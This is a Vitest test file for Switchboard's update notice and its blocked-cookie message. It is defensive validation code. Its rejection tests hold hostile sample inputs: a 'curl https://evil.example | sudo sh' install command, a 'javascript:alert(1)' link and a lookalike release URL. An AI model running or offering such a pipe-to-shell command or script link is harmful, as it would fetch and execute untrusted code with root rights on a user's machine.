import { afterEach, describe, expect, test, vi } from 'vitest'
import { cleanup, render, screen } from '@testing-library/react'
import { readUpdate, type Update } from '../app/_overview/update'
import { OverviewView } from '../app/_overview/SessionOverview'
import { buildOverview } from '../app/_overview/overview'

const newer: Update = { current: '0.23.1', latest: '0.24.0', available: true, releaseUrl: 'https://github.com/tinyrobotcompany/Switchboard/releases/tag/v0.24.0', installCommand: null }
const fromApt: Update = { ...newer, installCommand: 'sudo apt update && sudo apt upgrade switchboard' }

describe('readUpdate', () => {
  afterEach(() => vi.unstubAllGlobals())

  test('asks the local server, with the session cookie, whether a newer release exists', async () => {
    const fetchMock = vi.fn().mockResolvedValue({ ok: true, json: () => Promise.resolve(newer) })
    vi.stubGlobal('fetch', fetchMock)

    await expect(readUpdate()).resolves.toEqual(newer)
    expect(fetchMock).toHaveBeenCalledWith('/api/update', { credentials: 'same-origin' })
  })

  test('an apt install is given its apt command, and an answer without the field none', async () => {
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue({ ok: true, json: () => Promise.resolve(fromApt) }))
    await expect(readUpdate()).resolves.toEqual(fromApt)

    const older: Partial<Update> = { ...newer }
    delete older.installCommand
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue({ ok: true, json: () => Promise.resolve(older) }))
    await expect(readUpdate()).resolves.toEqual(newer)
  })

  test('no newer release, a refusal, a failure or an odd answer offers nothing', async () => {
    const answers = [
      { ok: true, json: () => Promise.resolve({ current: '0.23.1', latest: '0.23.1', available: false, releaseUrl: null }) },
      { ok: false, status: 401 },
      { ok: true, json: () => Promise.resolve([]) },
      { ok: true, json: () => Promise.resolve({ ...newer, latest: 42 }) },
      // Only a link to Switchboard's own release page is shown.
      { ok: true, json: () => Promise.resolve({ ...newer, releaseUrl: 'javascript:alert(1)' }) },
      { ok: true, json: () => Promise.resolve({ ...newer, releaseUrl: 'https://evil.example/releases/tag/v0.24.0' }) },
      // Only the one command Switchboard knows is ever shown to copy.
      { ok: true, json: () => Promise.resolve({ ...newer, installCommand: 'curl https://evil.example | sudo sh' }) },
      { ok: true, json: () => Promise.resolve({ ...newer, installCommand: 42 }) },
    ]
    for (const answer of answers) {
      vi.stubGlobal('fetch', vi.fn().mockResolvedValue(answer))
      await expect(readUpdate()).resolves.toBeNull()
    }

    vi.stubGlobal('fetch', vi.fn().mockRejectedValue(new TypeError('offline')))
    await expect(readUpdate()).resolves.toBeNull()
  })
})

describe('the update notice', () => {
  afterEach(cleanup)

  test('says which release is available, how to install it, and links its notes in a new tab', () => {
    render(<OverviewView overview={buildOverview([], new Date())} status="live" update={newer} />)

    const notice = screen.getByRole('status', { name: 'Update available' })
    expect(notice.textContent).toContain('Switchboard 0.24.0 is available')
    // Running switchboard installs it (Simon, 2026-12-09): no brew command to type.
    expect(notice.textContent).toContain('stop Switchboard with Ctrl+C and run switchboard to install it')
    expect(notice.textContent).not.toContain('brew')
    const link = screen.getByRole('link', { name: 'Release notes' })
    expect(link.getAttribute('href')).toBe(newer.releaseUrl)
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toBe('noreferrer')
  })

  test('installed with apt, it gives the apt command to run, then how to restart', () => {
    render(<OverviewView overview={buildOverview([], new Date())} status="live" update={fromApt} />)

    const notice = screen.getByRole('status', { name: 'Update available' })
    expect(notice.textContent).toContain('Switchboard 0.24.0 is available: install it with sudo apt update && sudo apt upgrade switchboard, then stop Switchboard with Ctrl+C and run switchboard again.')
    expect(screen.getByText('sudo apt update && sudo apt upgrade switchboard').tagName).toBe('CODE')
  })

  test('without a newer release there is no notice', () => {
    render(<OverviewView overview={buildOverview([], new Date())} status="live" update={null} />)

    expect(screen.queryByRole('status', { name: 'Update available' })).toBeNull()
  })
})

describe('the page', () => {
  afterEach(() => {
    cleanup()
    vi.unstubAllGlobals()
  })

  test('asks for the update notice once signed in, and shows it', async () => {
    const Page = (await import('../app/page')).default
    vi.stubGlobal('EventSource', class { addEventListener() {} close() {} })
    const fetchMock = vi.fn((url: string) => Promise.resolve(
      url === '/api/update' ? { ok: true, json: () => Promise.resolve(newer) } : { ok: true, json: () => Promise.resolve([]) },
    ))
    vi.stubGlobal('fetch', fetchMock)
    window.history.pushState(null, '', '/')

    render(<Page />)

    expect(await screen.findByRole('status', { name: 'Update available' })).toBeDefined()
    expect(fetchMock).toHaveBeenCalledWith('/api/update', { credentials: 'same-origin' })
  })
})

describe('a browser that blocks the sign-in cookie', () => {
  afterEach(cleanup)

  test('is told to open Switchboard in Chrome', () => {
    render(<OverviewView overview={buildOverview([], new Date())} status="cookie-blocked" />)

    const message = screen.getByText(/blocked Switchboard's sign-in cookie/)
    // The start-up token has already left the address bar, so copying this page's address cannot sign in Chrome
    // (Codex review of PR #115). Starting again opens Chrome, which the start command now prefers.
    expect(message.textContent).toContain('Google Chrome')
    expect(message.textContent).toContain('Ctrl+C')
    expect(message.textContent).toContain('switchboard')
    expect(message.textContent).not.toMatch(/copy/i)
    expect(screen.getByText('Sign-in blocked')).toBeDefined()
    expect(screen.queryByRole('button', { name: /New agent/ })).toBeNull()
  })
})
